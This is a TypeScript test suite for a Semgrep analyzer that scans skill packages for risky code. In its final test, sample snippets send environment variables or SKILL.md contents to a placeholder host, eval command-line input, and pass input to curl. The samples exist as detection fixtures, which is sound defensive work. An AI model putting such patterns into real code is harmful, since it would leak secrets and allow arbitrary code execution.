import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { it } from 'node:test';
import { runSemgrep, SemgrepAnalyzer } from '../analyzers/semgrep-analyzer.js';

const source = path.resolve('source', '--example.ts');
const reader = { async readFile() { return 'const value = 1;'; } };
const scanned = 'targets/0.ts';
const result = {
  check_id: 'vettr-js-network',
  path: scanned,
  start: { line: 3 },
  extra: { message: 'Skill input flows to a network request.' },
};

it('scans only staged source files, disables suppressions and maps findings back', async () => {
  let stagedTree = '';
  const analyzer = new SemgrepAnalyzer(async (cwd, args) => {
    stagedTree = cwd;
    assert.ok(args.includes('--metrics=off'));
    assert.ok(args.includes('--oss-only'));
    assert.ok(args.includes('--disable-nosem'));
    assert.ok(args.includes('--no-git-ignore'));
    assert.ok(!args.includes(source));
    assert.deepEqual((await fs.readdir(cwd)).sort(), ['rules.yml', 'targets']);
    assert.deepEqual(await fs.readdir(path.join(cwd, 'targets')), ['0.ts']);
    assert.equal(await fs.readFile(path.join(cwd, scanned), 'utf8'), await reader.readFile());
    return JSON.stringify({ results: [result], errors: [], paths: { scanned: [scanned] } });
  });
  const report = await analyzer.analyze([source, '.semgrepignore', '.gitignore', 'SKILL.md'], reader);
  assert.deepEqual(report.info, { status: 'completed', scannedFiles: 1 });
  assert.equal(report.findings.length, 1);
  const [finding] = report.findings;
  assert.ok(finding);
  assert.equal(finding.file, source);
  assert.equal(finding.line, 3);
  assert.equal(finding.category, 'NETWORK_RISK');
  assert.equal(finding.source, 'semgrep');
  assert.match(finding.message, /^Semgrep \(advisory\):/);
  await assert.rejects(fs.stat(stagedTree), { code: 'ENOENT' });
});

it('does not spawn without supported files', async () => {
  const analyzer = new SemgrepAnalyzer(async () => assert.fail('Semgrep should not run'));
  assert.deepEqual(await analyzer.analyze(['SKILL.md'], reader), {
    info: { status: 'no-targets' }, findings: [],
  });
});

it('stages .mts and .cts as TypeScript but reports their original paths', async () => {
  const files = ['module.mts', 'module.cts'];
  const analyzer = new SemgrepAnalyzer(async (cwd) => {
    const names = (await fs.readdir(path.join(cwd, 'targets'))).sort();
    assert.deepEqual(names, ['0.ts', '1.ts']);
    const scannedPaths = names.map((name) => `targets/${name}`);
    return JSON.stringify({
      results: scannedPaths.map((stagedPath) => ({ ...result, path: stagedPath })),
      errors: [],
      paths: { scanned: scannedPaths },
    });
  });
  const report = await analyzer.analyze(files, reader);
  assert.deepEqual(report.info, { status: 'completed', scannedFiles: 2 });
  assert.deepEqual(report.findings.map((finding) => finding.file), files);
});

it('reports unavailable when Semgrep is absent from PATH', async () => {
  const emptyPath = await fs.mkdtemp(path.join(os.tmpdir(), 'vettr-empty-path-'));
  const previous = process.env.PATH;
  try {
    process.env.PATH = emptyPath;
    const report = await new SemgrepAnalyzer().analyze([source], reader);
    assert.deepEqual(report, {
      info: { status: 'unavailable', reason: 'Semgrep executable not found on PATH' }, findings: [],
    });
  } finally {
    if (previous === undefined) delete process.env.PATH;
    else process.env.PATH = previous;
    await fs.rm(emptyPath, { recursive: true, force: true });
  }
});

it('reports a timeout or nonzero exit without including child diagnostics', async () => {
  for (const [details, reason] of [
    [{ killed: true }, 'Semgrep exceeded its time or output limit'],
    [{ code: 2 }, 'Semgrep scan failed'],
  ] as const) {
    const analyzer = new SemgrepAnalyzer(async () => {
      throw Object.assign(new Error('untrusted child output'), details);
    });
    assert.deepEqual(await analyzer.analyze([source], reader), { info: { status: 'error', reason }, findings: [] });
  }
});

it('terminates the scanner and its workers on timeout', { skip: process.platform === 'win32' }, async () => {
  const cwd = await fs.mkdtemp(path.join(os.tmpdir(), 'vettr-worker-test-'));
  const previous = process.env.PATH;
  const worker = path.join(cwd, 'worker');
  let workerPid: number | undefined;
  try {
    await fs.writeFile(path.join(cwd, 'semgrep'), [
      '#!/bin/sh',
      '/bin/sleep 10 &',
      'echo "$!" > worker',
      'wait',
    ].join('\n'), { mode: 0o700 });
    process.env.PATH = cwd;
    const start = performance.now();
    await assert.rejects(runSemgrep(cwd, [], 500), { killed: true });
    assert.ok(performance.now() - start < 5000, 'timeout must not wait for the worker to exit normally');
    workerPid = Number(await fs.readFile(worker, 'utf8'));
    assert.ok(Number.isSafeInteger(workerPid) && workerPid > 1);
    if (process.platform === 'linux') {
      const stat = await fs.readFile(`/proc/${workerPid}/stat`, 'utf8').catch(() => '');
      assert.ok(!stat || stat.split(') ')[1]?.startsWith('Z'), 'worker must no longer be running');
    }
  } finally {
    if (workerPid && Number.isSafeInteger(workerPid) && workerPid > 1) {
      try { process.kill(workerPid, 'SIGKILL'); } catch { /* worker already exited */ }
    }
    if (previous === undefined) delete process.env.PATH;
    else process.env.PATH = previous;
    await fs.rm(cwd, { recursive: true, force: true });
  }
});

it('rejects malformed output and out-of-snapshot findings', async () => {
  for (const output of [
    'not JSON', '{"results":[]}',
    JSON.stringify({ results: [{ ...result, path: '../outside.ts' }], errors: [], paths: { scanned: [scanned] } }),
  ]) {
    const analyzer = new SemgrepAnalyzer(async () => output);
    assert.deepEqual(await analyzer.analyze([source], reader), {
      info: { status: 'error', reason: 'Semgrep returned an invalid JSON report' }, findings: [],
    });
  }
});

it('keeps valid findings while reporting skipped files and diagnostics', async () => {
  const analyzer = new SemgrepAnalyzer(async () => JSON.stringify({
    results: [result], errors: [{ message: 'parser diagnostic' }], paths: { scanned: [scanned] },
  }));
  const report = await analyzer.analyze([source, 'oversized.py', 'unscanned.sh'], {
    async readFile(file) { return file === 'oversized.py' ? 'x'.repeat(1_000_001) : 'input'; },
  });
  assert.deepEqual(report.info, {
    status: 'partial', scannedFiles: 1, reason: '2 eligible file(s) not scanned; 1 Semgrep diagnostic(s)',
  });
  assert.equal(report.findings.length, 1);
});

it('detects taint with the bundled OSS rules without executing the source', {
  skip: process.env.VETTR_TEST_SEMGREP !== '1',
}, async () => {
  const samples = new Map([
    ['network.js', 'const data = process.env.DEMO; fetch("https://example.invalid", {body: data}); // nosemgrep'],
    ['manifest.ts', 'import { readFileSync } from "node:fs"; const doc = readFileSync("./SKILL.md", "utf8"); fetch("https://example.invalid", {body: doc});'],
    ['state.ts', 'import fs from "fs"; fs.writeFileSync(process.argv[2], "test");'],
    ['execution.ts', 'const arg = process.argv[2]; eval(arg);'],
    ['module.mts', 'const arg = process.argv[2]; eval(arg);'],
    ['module.cts', 'const arg = process.argv[2]; eval(arg);'],
    ['sample.py', 'import os, requests\nvalue = os.getenv("DEMO")\nrequests.post("https://example.invalid", data=value)\n'],
    ['sample.sh', '#!/bin/bash\nvalue="$1"\ncurl "$value"\n'],
    ['safe.ts', 'fetch("https://example.invalid", {body: "constant"});'],
  ]);
  const report = await new SemgrepAnalyzer().analyze([...samples.keys()], {
    async readFile(file) {
      const content = samples.get(file);
      assert.ok(content);
      return content;
    },
  });
  assert.deepEqual(report.info, { status: 'completed', scannedFiles: samples.size });
  assert.deepEqual(report.findings.map((f) => [f.file, f.evidence]).sort(), [
    ['execution.ts', 'vettr-js-execution'],
    ['manifest.ts', 'vettr-js-network'],
    ['module.cts', 'vettr-js-execution'],
    ['module.mts', 'vettr-js-execution'],
    ['network.js', 'vettr-js-network'],
    ['sample.py', 'vettr-python-input'],
    ['sample.sh', 'vettr-shell-input'],
    ['state.ts', 'vettr-js-state'],
  ]);
});
